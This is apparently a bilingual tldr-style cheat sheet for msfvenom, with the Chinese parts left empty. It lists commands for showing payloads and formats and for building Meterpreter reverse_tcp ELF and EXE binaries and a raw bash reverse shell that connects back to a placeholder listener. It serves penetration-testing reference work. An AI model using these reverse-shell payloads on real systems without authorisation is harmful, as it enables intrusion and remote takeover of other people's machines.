# msfvenom

## English introduction

> Manually generate payloads for metasploit.
> More information: <https://github.com/rapid7/metasploit-framework/wiki/How-to-use-msfvenom>.

## 中文介绍

## Command examples

- EN (no matching Chinese example): List payloads:

`msfvenom -l payloads`

- EN (no matching Chinese example): List formats:

`msfvenom -l formats`

- EN (no matching Chinese example): Show payload options:

`msfvenom -p {{payload}} --list-options`

- EN (no matching Chinese example): Create an ELF binary with a reverse TCP handler:

`msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST={{local_ip}} LPORT={{local_port}} -f elf -o {{path/to/binary}}`

- EN (no matching Chinese example): Create an EXE binary with a reverse TCP handler:

`msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={{local_ip}} LPORT={{local_port}} -f exe -o {{path/to/binary.exe}}`

- EN (no matching Chinese example): Create a raw bash with a reverse TCP handler:

`msfvenom -p cmd/unix/reverse_bash LHOST={{local_ip}} LPORT={{local_port}} -f raw`
